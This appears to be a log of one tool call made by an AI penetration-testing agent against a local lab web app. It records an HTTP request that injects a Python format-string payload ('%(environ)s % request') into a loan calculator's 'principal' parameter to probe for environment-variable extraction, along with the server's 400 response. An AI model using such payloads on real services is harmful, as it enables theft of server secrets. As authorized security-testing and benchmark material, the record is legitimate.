# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-6
- **Identifier**: test_percent_format_environ_on
- **Call ID**: 3JDKmVstPaTDSGditaXmt8XfQSi

## Parameters

Parameter generation took **50.04s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "identifier": "test_percent_format_environ_on_request",
  "params": {
    "url": "http://127.0.0.1:32848/total_loan_payments",
    "method": "GET",
    "headers": "Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI",
    "query-params": "principal=%(environ)s % request&payment=1&term=1",
    "redirect-times": 0,
    "timeout": 10,
    "https": "auto",
    "show-request": "no"
  },
  "call_expectations": "~5s; 400 not-a-number means request supports __getitem__ for 'environ' and returned a dict string (HUGE breakthrough - enables env var extraction); 500 means format fails on request; 400 forbidden chars means blocked by input filter"
}
```
``````````

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: auto
method: GET
query-params: principal=%(environ)s % request&payment=1&term=1
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (317 bytes):
GET /total_loan_payments?principal=%25%28environ%29s+%25+request&payment=1&term=1 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 221ns, connect: 191.769µs, server: 5.979464ms, total: 6.627435ms
[info] response: HTTP/1.1 400 BAD REQUEST (body size: 48)
[info] response packet [size:302] saved to /home/djx/yakit-projects/temp/http-response-3870417240.txt
[info] response packet (302 bytes):
HTTP/1.1 400 BAD REQUEST
Date: Fri, 04 Dec 2026 05:20:12 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 48

Computed `loan_principal` value is not a number.
``````````

## STDERR

(empty)
